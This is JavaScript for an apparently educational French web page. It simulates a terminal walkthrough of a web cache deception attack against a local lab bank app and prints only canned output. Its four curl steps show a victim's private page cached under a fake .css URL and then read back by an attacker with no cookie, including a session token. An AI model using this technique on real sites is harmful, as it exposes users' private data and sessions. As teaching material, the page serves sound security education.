/* ============================================================
   Web Cache Deception — fond particules + terminal interactif
   (simulation déterministe : aucune commande n'est réellement exécutée)
   ============================================================ */
(function () {
  "use strict";

  /* ---------------- 1. Fond particules ---------------- */
  (function particles() {
    var canvas = document.getElementById("bg");
    if (!canvas) return;
    var ctx = canvas.getContext("2d");
    var reduce = window.matchMedia && window.matchMedia("(prefers-reduced-motion: reduce)").matches;
    var w, h, pts, mouse = { x: -999, y: -999 };

    function resize() {
      w = canvas.width = window.innerWidth;
      h = canvas.height = window.innerHeight;
      var n = Math.min(reduce ? 60 : 150, Math.floor((w * h) / 14000));
      pts = [];
      for (var i = 0; i < n; i++) {
        pts.push({
          x: Math.random() * w, y: Math.random() * h,
          vx: (Math.random() - 0.5) * 0.18, vy: (Math.random() - 0.5) * 0.18,
          r: Math.random() * 1.3 + 0.4,
          a: Math.random() * 0.4 + 0.08,
          lav: Math.random() < 0.18
        });
      }
    }

    function draw() {
      ctx.clearRect(0, 0, w, h);
      for (var i = 0; i < pts.length; i++) {
        var p = pts[i];
        p.x += p.vx; p.y += p.vy;
        // répulsion douce au curseur
        var dx = p.x - mouse.x, dy = p.y - mouse.y, d2 = dx * dx + dy * dy;
        if (d2 < 14000) {
          var f = (14000 - d2) / 14000 * 0.6;
          var d = Math.sqrt(d2) || 1;
          p.x += (dx / d) * f; p.y += (dy / d) * f;
        }
        if (p.x < 0) p.x += w; if (p.x > w) p.x -= w;
        if (p.y < 0) p.y += h; if (p.y > h) p.y -= h;
        ctx.beginPath();
        ctx.arc(p.x, p.y, p.r, 0, 6.2832);
        ctx.fillStyle = p.lav ? "rgba(170,136,255," + p.a + ")" : "rgba(138,138,138," + p.a + ")";
        ctx.fill();
      }
      if (!reduce) requestAnimationFrame(draw);
    }

    window.addEventListener("resize", resize);
    window.addEventListener("mousemove", function (e) { mouse.x = e.clientX; mouse.y = e.clientY; });
    window.addEventListener("mouseout", function () { mouse.x = -999; mouse.y = -999; });
    resize();
    draw();
  })();

  /* ---------------- 2. Vidéo de démo : lecture auto à l'écran ---------------- */
  (function demoVideo() {
    var video = document.getElementById("demo-video");
    var fallback = document.getElementById("video-fallback");
    if (!video) return;

    // Fichier absent : on masque le lecteur et on affiche le message.
    // Une erreur réseau passagère ne suffit pas : on ne bascule que si
    // le navigateur n'a vraiment aucune source lisible.
    function showFallback() {
      if (video.readyState > 0 || video.networkState !== 3) return;
      video.hidden = true;
      if (fallback) fallback.hidden = false;
    }
    function showVideo() {
      video.hidden = false;
      if (fallback) fallback.hidden = true;
    }
    var src = video.querySelector("source");
    if (src) src.addEventListener("error", function () { setTimeout(showFallback, 0); });
    video.addEventListener("error", showFallback);
    video.addEventListener("loadedmetadata", showVideo);
    showFallback();

    if (!("IntersectionObserver" in window)) return;

    // Les navigateurs n'autorisent la lecture auto que sans le son :
    // la vidéo démarre muette, le visiteur active le son via les contrôles.
    video.muted = true;

    var autoPausing = false;  // pause déclenchée par le script
    var userPaused = false;   // pause volontaire du visiteur : on la respecte

    video.addEventListener("pause", function () {
      if (!autoPausing && !video.ended) userPaused = true;
      autoPausing = false;
    });
    video.addEventListener("play", function () { userPaused = false; });

    new IntersectionObserver(function (entries) {
      entries.forEach(function (e) {
        if (e.isIntersecting) {
          if (!userPaused && video.paused) {
            var p = video.play();
            if (p && p.catch) p.catch(function () { /* lecture auto refusée : les contrôles restent dispo */ });
          }
        } else if (!video.paused) {
          autoPausing = true;
          video.pause();
        }
      });
    }, { threshold: 0.5 }).observe(video);
  })();

  /* ---------------- 3. Terminal interactif ---------------- */
  var STEPS = [
    { id: 1, n: "Étape 1", t: "Reconnaissance",
      cmd: "curl -sI http://localhost:8080/assets/style.css | grep -i x-cache-status",
      h: "Prouver qu'un .css est mis en cache. Lance-la deux fois : MISS puis HIT." },
    { id: 2, n: "Étape 2", t: "La victime est piégée",
      cmd: "curl -s -b \"session=VICTIME\" http://localhost:8080/account/profile.css | grep -E 'Titulaire|Jeton'",
      h: "La victime connectée charge l'URL déguisée → le cache stocke sa page privée." },
    { id: 3, n: "Étape 3", t: "L'attaquant récolte",
      cmd: "curl -s http://localhost:8080/account/profile.css | grep -E 'Titulaire|Email|Jeton'",
      h: "Sans cookie. Tente-la AVANT l'étape 2 : tu seras refusé. C'est tout l'intérêt." },
    { id: 4, n: "Étape 4", t: "Contrôle",
      cmd: "curl -s http://localhost:8080/account | grep -i refuse",
      h: "Sans déguisement .css, la page n'est pas cachée → accès refusé." }
  ];

  var term = document.getElementById("term");
  var stepsBox = document.getElementById("steps");
  var form = document.getElementById("term-form");
  var input = document.getElementById("term-cmd");
  var replay = document.getElementById("replay");
  var browser = document.getElementById("browser");
  var browserBody = document.getElementById("browser-body");
  var browserUrl = document.getElementById("browser-url");

  if (!term || !form) return;

  var reconCount = 0, cacheWarm = false, started = false, doneIds = {};

  function esc(s) { return String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;"); }

  // Copie dans le presse-papier, avec repli pour les navigateurs anciens
  // ou les contextes non sécurisés (file://, http sans TLS).
  function copyText(text) {
    if (navigator.clipboard && navigator.clipboard.writeText) {
      return navigator.clipboard.writeText(text).catch(function () { return legacyCopy(text); });
    }
    return legacyCopy(text);
  }
  function legacyCopy(text) {
    return new Promise(function (resolve, reject) {
      var ta = document.createElement("textarea");
      ta.value = text;
      ta.setAttribute("readonly", "");
      ta.style.position = "fixed";
      ta.style.top = "-9999px";
      document.body.appendChild(ta);
      ta.select();
      try {
        var ok = document.execCommand("copy");
        document.body.removeChild(ta);
        ok ? resolve() : reject();
      } catch (e) { document.body.removeChild(ta); reject(e); }
    });
  }

  function buildSteps() {
    stepsBox.innerHTML = "";
    STEPS.forEach(function (s) {
      var card = document.createElement("div");
      card.className = "step-card" + (doneIds[s.id] ? " done" : "");
      card.innerHTML =
        '<div class="step-top">' +
          '<span class="n">' + s.n + '</span>' +
          '<span class="t">' + s.t + '</span>' +
          (doneIds[s.id] ? '<span class="chk">✓ jouée</span>' : '') +
        '</div>' +
        '<p class="step-h">' + s.h + '</p>' +
        '<div class="step-cmd">' +
          '<code>' + esc(s.cmd) + '</code>' +
          '<button type="button" class="copy-btn">Copier</button>' +
        '</div>';
      var btn = card.querySelector(".copy-btn");
      btn.addEventListener("click", function () {
        // Bonus : on pré-remplit aussi le terminal, prêt pour la touche Entrée.
        input.value = s.cmd;
        copyText(s.cmd).then(function () {
          btn.textContent = "Copié ✓";
          btn.classList.add("ok");
          input.focus();
        }, function () {
          // La copie a échoué : au moins le champ est rempli.
          btn.textContent = "Collé dans le terminal";
          input.focus();
        });
        setTimeout(function () { btn.textContent = "Copier"; btn.classList.remove("ok"); }, 1600);
      });
      stepsBox.appendChild(card);
    });
  }

  function markDone(id) { doneIds[id] = true; buildSteps(); }

  function write(html) {
    if (!started) { term.innerHTML = ""; started = true; }
    var d = document.createElement("div");
    d.innerHTML = html;
    term.appendChild(d);
    term.scrollTop = term.scrollHeight;
  }

  function echo(cmd) { write('<span class="prompt">$ </span><span class="cmd">' + esc(cmd) + "</span>"); }
  function out(lines, cls) {
    (Array.isArray(lines) ? lines : [lines]).forEach(function (l) {
      write('<span class="out ' + (cls || "") + '">' + l + "</span>");
    });
  }
  function note(txt) { write('<span class="note">// ' + esc(txt) + "</span>"); }

  function showLeak() {
    browserUrl.textContent = "http://localhost:8080/account/profile.css";
    browserBody.innerHTML =
      '<div class="leak-card">' +
        '<div class="leak-bank">MaBanque</div>' +
        '<h3>Espace personnel</h3>' +
        '<div class="leak-row"><span>Titulaire</span><span>Martin Durand</span></div>' +
        '<div class="leak-row"><span>Email</span><span>martin.durand@exemple.fr</span></div>' +
        '<div class="leak-row"><span>Solde</span><span>1 240,00 EUR</span></div>' +
        '<div class="leak-row token"><span>Jeton de session</span><span>a1b2c3d4e5f6a7b8c9d0e1f2</span></div>' +
        '<div class="leak-warn">&#9888; Données privées servies par le cache, sans authentification.</div>' +
      '</div>';
    browser.setAttribute("data-empty", "false");
    replay.hidden = false;
  }

  function handle(raw) {
    var cmd = raw.trim();
    if (!cmd) return;
    echo(cmd);
    replay.hidden = false;
    var c = cmd.toLowerCase();

    if (c.indexOf("style.css") !== -1) {
      reconCount++;
      if (reconCount === 1) { out('X-Cache-Status: <span class="miss">MISS</span>'); note("1er appel — le cache ne l'a pas encore."); }
      else { out('X-Cache-Status: <span class="hit">HIT</span>'); note("servi par le cache."); }
      markDone(1);
      return;
    }

    if (c.indexOf("profile.css") !== -1) {
      if (c.indexOf("session=victime") !== -1) {
        cacheWarm = true;
        out(["&lt;p&gt;&lt;b&gt;Titulaire :&lt;/b&gt; Martin Durand&lt;/p&gt;",
             "&lt;p&gt;&lt;b&gt;Jeton de session :&lt;/b&gt; &lt;code&gt;a1b2c3d4e5f6a7b8c9d0e1f2&lt;/code&gt;&lt;/p&gt;"]);
        note("page compte renvoyée par l'origine → mise en cache car l'URL finit par .css.");
        markDone(2);
        return;
      }
      // attaquant, sans cookie
      var isHead = /\s-s?i\b/.test(c) || c.indexOf("-si") !== -1 || c.indexOf("-i ") !== -1;
      if (isHead) {
        out('X-Cache-Status: ' + (cacheWarm ? '<span class="hit">HIT</span>' : '<span class="miss">MISS</span>'));
        if (!cacheWarm) note("rien en cache pour l'instant.");
        return;
      }
      if (cacheWarm) {
        out(["&lt;p&gt;&lt;b&gt;Titulaire :&lt;/b&gt; Martin Durand&lt;/p&gt;",
             "&lt;p&gt;&lt;b&gt;Email :&lt;/b&gt; martin.durand@exemple.fr&lt;/p&gt;",
             "&lt;p&gt;&lt;b&gt;Jeton de session :&lt;/b&gt; &lt;code&gt;a1b2c3d4e5f6a7b8c9d0e1f2&lt;/code&gt;&lt;/p&gt;"]);
        note("servi par le cache, sans authentification. → regarde le navigateur.");
        showLeak();
        markDone(3);
      } else {
        out('&lt;h1&gt;Acces refuse&lt;/h1&gt;', "refuse");
        note("le cache est vide : l'attaquant n'a encore rien. Lance l'étape 2 d'abord.");
      }
      return;
    }

    if (c.indexOf("/account") !== -1) {
      out('&lt;h1&gt;Acces refuse&lt;/h1&gt;', "refuse");
      note("/account (sans .css) n'est pas caché → la faille vient bien du déguisement.");
      markDone(4);
      return;
    }

    write('<span class="err">commande non reconnue — clique une étape ci-dessus pour la pré-remplir.</span>');
  }

  form.addEventListener("submit", function (e) {
    e.preventDefault();
    handle(input.value);
    input.value = "";
  });

  replay.addEventListener("click", function () {
    reconCount = 0; cacheWarm = false; started = false; doneIds = {};
    term.innerHTML = '<div class="term-idle">// tape une commande ou clique une étape ci-dessus</div>';
    browser.setAttribute("data-empty", "true");
    browserUrl.textContent = "http://localhost:8080/";
    browserBody.innerHTML = '<p class="browser-hint">Le navigateur de l\'attaquant (non connecté) affichera ici la page privée volée, une fois le cache empoisonné.</p>';
    replay.hidden = true;
    buildSteps();
    input.focus();
  });

  buildSteps();
})();
